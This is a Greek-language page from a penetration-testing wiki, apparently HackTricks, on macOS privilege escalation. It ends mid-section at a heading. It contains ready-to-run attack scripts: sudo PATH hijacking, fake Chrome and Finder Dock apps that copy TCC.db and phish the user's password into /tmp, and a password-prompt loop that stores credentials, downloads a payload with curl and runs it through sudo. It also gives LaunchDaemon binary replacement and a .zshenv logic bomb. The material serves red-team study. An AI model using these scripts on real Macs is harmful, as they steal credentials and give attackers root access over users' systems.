# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>Κλιμάκωση προνομίων στο macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>Κλιμάκωση προνομίων TCC

Αν αναζητάτε πληροφορίες για την κλιμάκωση προνομίων TCC, μεταβείτε εδώ:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Κλιμάκωση προνομίων στο Linux

Πολλές τεχνικές κλιμάκωσης προνομίων που επηρεάζουν το Linux ή άλλα συστήματα τύπου Unix ισχύουν και για το macOS. Δείτε:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Αλληλεπίδραση χρήστη

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Υφαρπαγή του sudo

Μπορείτε να βρείτε την αρχική [τεχνική υφαρπαγής του sudo στην ανάρτηση για την κλιμάκωση προνομίων στο Linux](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

Ωστόσο, το macOS **διατηρεί** το **`PATH`** του χρήστη όταν αυτός εκτελεί **`sudo`**. Αυτό σημαίνει ότι ένας άλλος τρόπος για να πραγματοποιηθεί αυτή η επίθεση είναι να **υφαρπάξετε άλλα εκτελέσιμα αρχεία** που το θύμα θα εκτελέσει όταν **χρησιμοποιεί το sudo:**

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Σημειώστε ότι ένας χρήστης που χρησιμοποιεί το τερματικό είναι πολύ πιθανό να έχει εγκαταστήσει το **Homebrew**. Επομένως, είναι πιθανό να υφαρπάξετε εκτελέσιμα αρχεία στο **`/opt/homebrew/bin`**.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Παραποίηση ταυτότητας του Dock

Χρησιμοποιώντας λίγη **κοινωνική μηχανική** , θα μπορούσατε να **παραστήσετε, για παράδειγμα, το Google Chrome** στο Dock και στην πραγματικότητα να εκτελέσετε το δικό σας σενάριο:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Μερικές προτάσεις:

- Ελέγξτε αν υπάρχει το Chrome στο Dock και, αν ναι, **αφαιρέστε** αυτήν την καταχώριση και **προσθέστε** την **ψεύτικη** **καταχώριση του Chrome στην ίδια θέση** στον πίνακα του Dock.

<details>
<summary>Σενάριο παραποίησης ταυτότητας του Chrome στο Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Μερικές προτάσεις:

- Δεν **μπορείτε να αφαιρέσετε το Finder από το Dock**, οπότε, αν πρόκειται να το προσθέσετε στο Dock, μπορείτε να τοποθετήσετε το ψεύτικο Finder ακριβώς δίπλα στο πραγματικό. Για να το κάνετε αυτό, πρέπει να **προσθέσετε την καταχώριση του ψεύτικου Finder στην αρχή του πίνακα του Dock**.
- Μια άλλη επιλογή είναι να μην το τοποθετήσετε στο Dock και απλώς να το ανοίξετε· το «Το Finder ζητά να ελέγξει το Finder» δεν είναι και τόσο παράξενο.
- Μια άλλη επιλογή για **κλιμάκωση σε root χωρίς να ζητηθεί** ο κωδικός πρόσβασης μέσω ενός απαίσιου παραθύρου, είναι να κάνετε το Finder να ζητήσει πράγματι τον κωδικό πρόσβασης για να εκτελέσει μια ενέργεια με αυξημένα δικαιώματα:
  - Ζητήστε από το Finder να αντιγράψει ένα νέο αρχείο **`/etc/pam.d`** **`sudo`** (Το μήνυμα που ζητά τον κωδικό πρόσβασης θα αναφέρει «Το Finder θέλει να αντιγράψει το sudo»)
  - Ζητήστε από το Finder να αντιγράψει ένα νέο **πρόσθετο εξουσιοδότησης** (Μπορείτε να ορίσετε το όνομα του αρχείου, ώστε το μήνυμα που ζητά τον κωδικό πρόσβασης να αναφέρει «Το Finder θέλει να αντιγράψει το Finder.bundle»)

<details>
<summary>Σενάριο παραποίησης ταυτότητας του Finder στο Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Ηλεκτρονικό ψάρεμα μέσω προτροπής κωδικού πρόσβασης + επαναχρησιμοποίηση του sudo

Το κακόβουλο λογισμικό εκμεταλλεύεται συχνά την αλληλεπίδραση του χρήστη για να **υποκλέψει έναν κωδικό πρόσβασης με δικαιώματα sudo** και να τον επαναχρησιμοποιήσει μέσω προγραμματισμού. Μια συνηθισμένη ροή:

1. Εντοπίστε τον συνδεδεμένο χρήστη με την εντολή `whoami`.
2. **Επαναλάβετε τις προτροπές για κωδικό πρόσβασης** έως ότου η εντολή `dscl . -authonly "$user" "$pw"` επιστρέψει επιτυχία.
3. Αποθηκεύστε προσωρινά τα διαπιστευτήρια (π.χ. `/tmp/.pass`) και εκτελέστε προνομιούχες ενέργειες με το `sudo -S` (κωδικός πρόσβασης μέσω stdin).

Παράδειγμα ελάχιστης αλυσίδας:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

Στη συνέχεια, ο κλεμμένος κωδικός πρόσβασης μπορεί να επαναχρησιμοποιηθεί για να **καταργηθεί η καραντίνα του Gatekeeper με την εντολή `xattr -c`**, να αντιγραφούν LaunchDaemons ή άλλα προνομιούχα αρχεία και να εκτελεστούν πρόσθετα στάδια χωρίς αλληλεπίδραση.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Επικύρωση υποκλαπέντων κωδικών πρόσβασης μέσω PAM

Μια προτροπή ασφαλούς εισαγωγής κειμένου με εγγενή εμφάνιση μπορεί να συλλέξει έναν υποψήφιο κωδικό πρόσβασης λογαριασμού και να τον επικυρώσει εντός της ίδιας διεργασίας μέσω PAM, αντί να εκκινήσει τα `dscl`, `security` ή `osascript`. Η καλούσα διεργασία ξεκινά μια συναλλαγή PAM με το `pam_start`, παρέχει τον υποψήφιο κωδικό μέσω μιας συνάρτησης επανάκλησης συνομιλίας, καλεί το `pam_authenticate` και κλείνει τη συναλλαγή με το `pam_end`. Ένας αποτυχημένος έλεγχος μπορεί να επιστρέψει στο πεδίο κωδικού πρόσβασης· ένας επιτυχής έλεγχος επιβεβαιώνει τον κωδικό χωρίς να εκκινήσει ξεχωριστή διεργασία επαλήθευσης. Η επαλήθευση μέσω PAM από μόνη της **δεν** αυξάνει τα δικαιώματα της καλούσας διεργασίας ούτε εξουσιοδοτεί προνομιούχες λειτουργίες.<sup>[[9]](#references)[[10]](#references)</sup>

Αν οι κωδικοί πρόσβασης σύνδεσης και Keychain είναι ίδιοι, ο υποκλαπείς κωδικός μπορεί επίσης να χρησιμοποιηθεί για λειτουργίες που απαιτούν τον τρέχοντα κωδικό πρόσβασης Keychain· ανατρέξτε στους [περιορισμούς ACL και λίστας διαμερισμάτων του Keychain](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Νεότερα διανύσματα ειδικά για macOS (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>Το καταργημένο `AuthorizationExecuteWithPrivileges` εξακολουθεί να λειτουργεί

Το `AuthorizationExecuteWithPrivileges` καταργήθηκε στην έκδοση 10.7, αλλά **εξακολουθεί να λειτουργεί στα Sonoma/Sequoia**. Πολλά εμπορικά προγράμματα ενημέρωσης καλούν το `/usr/libexec/security_authtrampoline` με μια μη έμπιστη διαδρομή. Αν το δυαδικό αρχείο-στόχος είναι εγγράψιμο από τον χρήστη, μπορείτε να τοποθετήσετε εκεί ένα trojan και να εκμεταλλευτείτε τη νόμιμη προτροπή:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

Συνδυάστε το με τα **τεχνάσματα παραπλάνησης που αναφέρθηκαν παραπάνω** για να εμφανίσετε ένα πειστικό παράθυρο διαλόγου κωδικού πρόσβασης.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Έλεγχος βοηθητικών προγραμμάτων με προνόμια / XPC

Πολλές σύγχρονες επιθέσεις αύξησης προνομίων σε macOS μέσω λογισμικού τρίτων ακολουθούν το ίδιο μοτίβο: ένα **LaunchDaemon με δικαιώματα root** εκθέτει μια **υπηρεσία Mach/XPC** από το **`/Library/PrivilegedHelperTools`** και, στη συνέχεια, το βοηθητικό πρόγραμμα είτε **δεν επικυρώνει τον πελάτη**, τον επικυρώνει **πολύ αργά** (συνθήκη ανταγωνισμού PID) ή εκθέτει μια **μέθοδο με δικαιώματα root** που χρησιμοποιεί μια **διαδρομή/δέσμη ενεργειών ελεγχόμενη από τον χρήστη**. Αυτή η κατηγορία σφαλμάτων βρίσκεται πίσω από πολλά πρόσφατα σφάλματα βοηθητικών προγραμμάτων σε προγράμματα-πελάτες VPN, προγράμματα εκκίνησης παιχνιδιών και προγράμματα ενημέρωσης.<sup>[[2]](#references)</sup>

Γρήγορη λίστα ελέγχου για διαλογή:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Δώστε ιδιαίτερη προσοχή σε βοηθητικά προγράμματα που:

- συνεχίζουν να δέχονται αιτήματα **μετά την απεγκατάσταση** , επειδή η εργασία παρέμεινε φορτωμένη στο `launchd`
- εκτελούν δέσμες ενεργειών ή διαβάζουν ρυθμίσεις από το **`/Applications/...`** ή άλλες διαδρομές εγγράψιμες από χρήστες χωρίς δικαιώματα root
- βασίζονται σε επικύρωση ομότιμων βάσει **PID** ή μόνο βάσει **αναγνωριστικού πακέτου** , η οποία μπορεί να είναι ευάλωτη σε συνθήκες ανταγωνισμού

Για περισσότερες λεπτομέρειες σχετικά με σφάλματα εξουσιοδότησης βοηθητικών προγραμμάτων, δείτε [αυτή τη σελίδα](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md).

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Διαδρομές συστήματος αρχείων που περνούν σε κέλυφος με δικαιώματα root

Ένας προνομιούχος agent παρακολούθησης αρχείων μπορεί να μετατρέψει τη δημιουργία ενός συνηθισμένου αρχείου σε εκτέλεση κώδικα, αν μορφοποιήσει τη διαδρομή `srcFile` ή `trgfile` του συμβάντος σε εντολή και την εκτελέσει με το `NSTask` ως `/bin/bash -c`. Στις αναφερόμενες εκδόσεις 4.4.3.148–5.0.1 του agent Proofpoint ITM για macOS, η υπηρεσία FAM με δικαιώματα root το έκανε αυτό όταν το OneDrive Known Folder Move (KFM) ανέφερε αλλαγές σε έναν διαχειριζόμενο φάκελο `~/Documents` ή `~/Desktop`. Τα διπλά εισαγωγικά γύρω από τη διαδρομή **δεν** την προστάτευαν: το Bash εξακολουθεί να αξιολογεί το `$(...)` και τα backticks μέσα σε διπλά εισαγωγικά.<sup>[[11]](#references)</sup>

Για μια εξουσιοδοτημένη δοκιμή, επιβεβαιώστε ότι το FAM εκτελείται ως root και λαμβάνει συμβάντα από έναν κατάλογο που διαχειρίζεται το OneDrive KFM. Το ελεγχόμενο όνομα αρχείου πρέπει να περιέχει κυριολεκτικά τη σύνταξη του κελύφους, χωρίς να την εκτελεί το κέλυφος δημιουργίας. Ένα όνομα αρχείου δεν μπορεί να περιέχει `/`, επομένως δεν μπορεί να χρησιμοποιηθεί ως ενιαίο όνομα αρχείου μια υποκατάσταση που περιλαμβάνει διαδρομή. Επαληθεύστε την πραγματική ταυτότητα της υπηρεσίας αντί να τη συμπεραίνετε από την ιδιοκτησία ενός αρχείου-δείκτη.<sup>[[11]](#references)</sup>

**Μη λειτουργικός έλεγχος ονόματος αρχείου:** Το παρακάτω παράδειγμα δεν δημιουργεί το επιθυμητό αρχείο. Το `/` μέσα στην κυριολεκτική υποκατάσταση αντιμετωπίζεται ως διαχωριστικό διαδρομής και όχι ως τμήμα ονόματος αρχείου, επομένως η τελική ανάγνωση δεν μπορεί να αποδείξει εκτέλεση με δικαιώματα root.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

Το ίδιο σφάλμα μετατροπής διαδρομής σε εντολή κελύφους εμφανίστηκε και κατά τους ελέγχους ετικετών Microsoft Information Protection (MIP) σε αρχεία `.docx`, `.xlsx` και `.pptx`: η `OITMIPLabels.initWithFile:` δημιουργούσε εντολή κελύφους για το `/usr/bin/file`, ενώ η `getXMLFromDoc:` δημιουργούσε μία για το `unzip -p` και το `docProps/custom.xml`. Πρόκειται για μια **εναλλακτική ενεργοποίηση της ίδιας έγχυσης**, όχι για ξεχωριστό μηχανισμό εκμετάλλευσης· επιβεβαιώστε ότι η λειτουργία επεξεργασίας ετικετών χειρίζεται πράγματι το ελεγχόμενο αρχείο πριν από τη δοκιμή.<sup>[[11]](#references)</sup>

Για την ανάλυση του δυαδικού αρχείου, εξετάστε τα σημεία κλήσης του `NSTask setLaunchPath:` στον agent Mach-O ARM64, ακολουθήστε τις χρήσεις της συμβολοσειράς `/bin/bash` και εντοπίστε την προέλευση των ορισμάτων του `NSString stringWithFormat:` μέχρι τις διαδρομές συμβάντων συστήματος αρχείων ή εγγράφων. Χρησιμοποιήστε το `fs_usage` για να συσχετίσετε τη δημιουργία αρχείων, την παράδοσή τους από το FileProvider και την επεξεργασία τους από την υπηρεσία. Οι αναφερόμενες μέθοδοι χρησιμοποιούσαν το ίδιο μοτίβο εκκίνησης κελύφους· δείτε την [επιθεώρηση εφαρμογών macOS](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage) για βασικές αρχές ιχνηλάτησης.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>Κληρονόμηση περιβάλλοντος σεναρίων του PackageKit (CVE-2024-27822)

Μέχρι να το διορθώσει η Apple στα **Sonoma 14.5**, **Ventura 13.6.7** και **Monterey 12.7.5**, οι εγκαταστάσεις που ξεκινούσε ο χρήστης μέσω του **`Installer.app`** / **`PackageKit.framework`** μπορούσαν να εκτελούν **σενάρια PKG ως root μέσα στο περιβάλλον του τρέχοντος χρήστη**. Αυτό σημαίνει ότι ένα πακέτο που χρησιμοποιεί **`#!/bin/zsh`** θα φόρτωνε το **`~/.zshenv`** του εισβολέα και θα το εκτελούσε ως **root** όταν το θύμα εγκαθιστούσε το πακέτο.<sup>[[3]](#references)</sup>

Αυτό είναι ιδιαίτερα ενδιαφέρον ως **λογική βόμβα**: χρειάζεστε μόνο αρχική πρόσβαση στον λογαριασμό του χρήστη και ένα εγγράψιμο αρχείο εκκίνησης κελύφους και, έπειτα, περιμένετε να εκτελέσει ο χρήστης οποιοδήποτε ευάλωτο πρόγραμμα εγκατάστασης που βασίζεται στο **zsh** . Αυτό γενικά **δεν** ισχύει για αναπτύξεις **MDM/Munki** , επειδή εκτελούνται μέσα στο περιβάλλον του χρήστη root.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

Αν θέλετε μια πιο αναλυτική εξέταση της κατάχρησης ειδικά των προγραμμάτων εγκατάστασης, δείτε επίσης [αυτή τη σελίδα](macos-files-folders-and-binaries/macos-installers-abuse.md).

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>Σύγκρουση προορισμού εγκατάστασης μέσω του `.localized`

Ορισμένα προγράμματα εγκατάστασης τρίτων καταχωρίζουν έναν LaunchDaemon με δικαιώματα root, του οποίου το εκτελέσιμο αναφέρεται με μια σταθερή διαδρομή μέσα στο `/Applications/Target.app`. Αν ένας εισβολέας μπορεί να δημιουργήσει πρώτος αυτό το πακέτο εφαρμογής με **διαφορετικό αναγνωριστικό πακέτου**, το Installer ενδέχεται να διατηρήσει το δόλωμα και να τοποθετήσει την πραγματική εφαρμογή στο `/Applications/Target.localized/Target.app`. Ο δαίμονας εξακολουθεί να δείχνει στην αρχική διαδρομή. Επομένως, ένα εκτελέσιμο που ελέγχεται από τον εισβολέα και βρίσκεται μέσα στο πακέτο-δόλωμα μπορεί αργότερα να εκτελεστεί ως root.<sup>[[8]](#references)</sup>

Οι σημαντικές προϋποθέσεις είναι οι εξής:<sup>[[8]](#references)</sup>

1. Ο εισβολέας μπορεί να δημιουργήσει ή να ελέγξει την αναμενόμενη διαδρομή της εφαρμογής.
2. Το πακέτο δεν αφαιρεί το αντικρουόμενο πακέτο εφαρμογής.
3. Η προνομιούχα εργασία χρησιμοποιεί μια σταθερά ορισμένη διαδρομή μέσα σε αυτό το πακέτο.
4. Ο χρήστης ή μια ροή εργασιών MDM εγκαθιστά το πακέτο και καταχωρίζει την εργασία.

Αναζητήστε πακέτα εφαρμογών που έχουν μετακινηθεί και, στη συνέχεια, εξετάστε τους στόχους των LaunchDaemon με τον βρόχο απαρίθμησης της επόμενης ενότητας:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

Ένα ασφαλέστερο πρόγραμμα εγκατάστασης εντοπίζει την τελική θέση του πακέτου εφαρμογής και διατηρεί τα προνομιούχα εκτελέσιμα σε θέση που ανήκει στον χρήστη root, όπως η `/Library/PrivilegedHelperTools`. Θα πρέπει επίσης να επαληθεύει την ιδιοκτησία και την υπογραφή κώδικα πριν καταχωρίσει ή ξεκινήσει την εργασία.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Παραβίαση στόχου LaunchDaemon με εγγράψιμη διαδρομή

Ένα plist LaunchDaemon μπορεί να ανήκει στον root, ενώ η καταχώριση `Program` ή η πρώτη καταχώριση `ProgramArguments` δείχνει σε έναν κατάλογο εγγράψιμο από τον χρήστη. Ελέγξτε **ολόκληρη τη διαδρομή**, όχι μόνο τα δικαιώματα του εκτελέσιμου αρχείου. Αν ο γονικός κατάλογος είναι εγγράψιμος, ένας εισβολέας μπορεί να μετονομάσει ένα εκτελέσιμο που ανήκει στον root και να δημιουργήσει ένα αντικαταστάτη στην ίδια διαδρομή. Το αντικατασταθέν αρχείο εκτελείται ως root την επόμενη φορά που ξεκινά η εργασία. Αρκεί μια επανεκκίνηση ή μια συνήθης επανεκκίνηση της υπηρεσίας. Ο εισβολέας δεν χρειάζεται άδεια για να εκτελέσει το `launchctl bootstrap` στον τομέα του συστήματος.<sup>[[7]](#references)</sup>

Καταγράψτε πρώτα κάθε στόχο και τον άμεσο γονικό του κατάλογο:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Όταν το αρχείο ή ο γονικός του κατάλογος είναι εγγράψιμος, διατηρήστε το αρχικό δυαδικό αρχείο και αντικαταστήστε τη διαδρομή με ένα εκτελέσιμο ωφέλιμο φορτίο. Έπειτα περιμένετε να επανεκκινηθεί ο ήδη φορτωμένος δαίμονας.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>Αγώνας δρόμου μεταξύ δείκτη διαπιστευτηρίων και XNU SMR (CVE-2025-24118)

Η ευάλωτη διαδρομή `kauth_cred_proc_update` ενημέρωνε το `proc_ro.p_ucred` με το μη ατομικό API `zalloc_ro_mut`, ενώ οι αναγνώστες SMR φόρτωναν τον δείκτη χωρίς κλείδωμα. Η δημόσια μέθοδος ενεργοποίησης χρησιμοποιεί ένα ειδικά προετοιμασμένο δυαδικό αρχείο setgid. Ένα νήμα εναλλάσσεται μεταξύ των πραγματικών και των ενεργών αναγνωριστικών ομάδας του, ενώ ένα άλλο νήμα καλεί επανειλημμένα μια κλήση συστήματος, όπως την `getgid()`.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Αντιμετωπίστε το ως **πρωτογενή μηχανισμό εκμετάλλευσης αγώνα δρόμου**, όχι ως έτοιμο exploit για απόκτηση δικαιωμάτων root. Το δημοσιευμένο PoC αποδεικνύει ότι ένας δείκτης διαπιστευτηρίων μπορεί να κατακερματιστεί. Συνήθως καταλήγει σε πανικό πυρήνα. Ο ερευνητής αναπαρήγαγε την αλλοίωση μόνο σε Intel και δεν παρείχε ντετερμινιστικό έλεγχο του αντικειμένου διαπιστευτηρίων που προκύπτει. Η Apple άλλαξε την ενημέρωση σε ατομική ανταλλαγή δεικτών στο macOS 15.3.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Παράκαμψη SIP μέσω του Βοηθού μετεγκατάστασης («Migraine», CVE-2023-32369)

Ακόμη κι αν έχετε ήδη δικαιώματα root, το SIP εξακολουθεί να αποκλείει τις εγγραφές σε τοποθεσίες συστήματος. Το σφάλμα **Migraine** εκμεταλλεύεται το δικαίωμα του Βοηθού μετεγκατάστασης `com.apple.rootless.install.heritable` για να δημιουργήσει μια θυγατρική διεργασία που κληρονομεί την παράκαμψη του SIP και αντικαθιστά προστατευμένες διαδρομές (π.χ., `/System/Library/LaunchDaemons`).<sup>[[5]](#references)</sup> Η αλυσίδα:

1. Αποκτήστε δικαιώματα root σε ενεργό σύστημα.
2. Ενεργοποιήστε το `systemmigrationd` με ειδικά διαμορφωμένη κατάσταση, ώστε να εκτελέσει ένα δυαδικό αρχείο που ελέγχεται από τον εισβολέα.
3. Χρησιμοποιήστε το κληρονομημένο δικαίωμα για να τροποποιήσετε αρχεία που προστατεύονται από το SIP, διατηρώντας την αλλαγή ακόμη και μετά την επανεκκίνηση.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>Λαθραία διοχέτευση εκφράσεων NSPredicate/XPC (κατηγορία σφαλμάτων CVE-2023-23530/23531)

